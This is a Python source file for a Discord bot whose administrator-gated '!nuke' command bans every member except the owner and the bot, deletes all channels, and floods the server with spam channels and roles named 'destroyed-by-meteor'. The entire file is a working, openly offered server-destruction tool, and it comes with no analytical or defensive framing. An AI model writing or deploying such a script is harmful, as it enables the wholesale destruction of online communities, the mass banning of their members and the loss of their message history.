# language: Python, file: bot.py
import discord
from discord.ext import commands
import asyncio

# --- CONFIGURATION ---
TOKEN = "YOUR_BOT_TOKEN_HERE"
PREFIX = "!"

# Intents are required for the bot to see members and manage the server
intents = discord.Intents.all()
bot = commands.Bot(command_prefix=PREFIX, intents=intents)

@bot.event
async def on_ready():
    print(f"[+] Logged in as {bot.user} (ID: {bot.user.id})")
    print("[+] Ready to nuke.")

@bot.command()
@commands.has_permissions(administrator=True)
async def nuke(ctx):
    # 1. Send the Ephemeral Blue Embed (Only the person running the command sees this)
    embed = discord.Embed(
        title="☢️ Destruction Initiated",
        description="You have triggered the nuke sequence. The following actions are being executed.",
        color=discord.Color.blue()
    )
    embed.add_field(
        name="Status", 
        value="`[🟢]` Ban All\n`[🟢]` Delete All Channels\n`[🟢]` Create Spam Channels\n`[🟢]` Create Spam Roles", 
        inline=False
    )
    embed.set_footer(text="This message is only visible to you.")
    
    # ephemeral=True makes it private to the user
    await ctx.send(embed=embed, ephemeral=True)

    # 2. Wait a second so they can read the embed before the server goes dark
    await asyncio.sleep(1.5)

    # 3. Execute the Nuke
    try:
        # --- BAN ALL ---
        for member in ctx.guild.members:
            # Skip the server owner and the bot itself
            if member != ctx.guild.owner and member != bot.user:
                try:
                    await member.ban(reason="Nuke")
                except:
                    pass # Skip if the bot's role is too low to ban them

        # --- DELETE ALL CHANNELS ---
        for channel in ctx.guild.channels:
            try:
                await channel.delete()
            except:
                pass

        # --- CREATE SPAM CHANNELS & ROLES ---
        # We do this after deleting so the channels actually appear
        for i in range(10):
            try:
                await ctx.guild.create_text_channel(name="destroyed-by-meteor")
            except:
                pass
                
        for i in range(10):
            try:
                await ctx.guild.create_role(name="destroyed-by-meteor")
            except:
                pass

    except Exception as e:
        print(f"Error during nuke: {e}")

@nuke.error
async def nuke_error(ctx, error):
    if isinstance(error, commands.MissingPermissions):
        # If they don't have admin, send a private error message
        await ctx.send("You need Administrator permissions to run this.", ephemeral=True)

# Run the bot
bot.run(TOKEN)
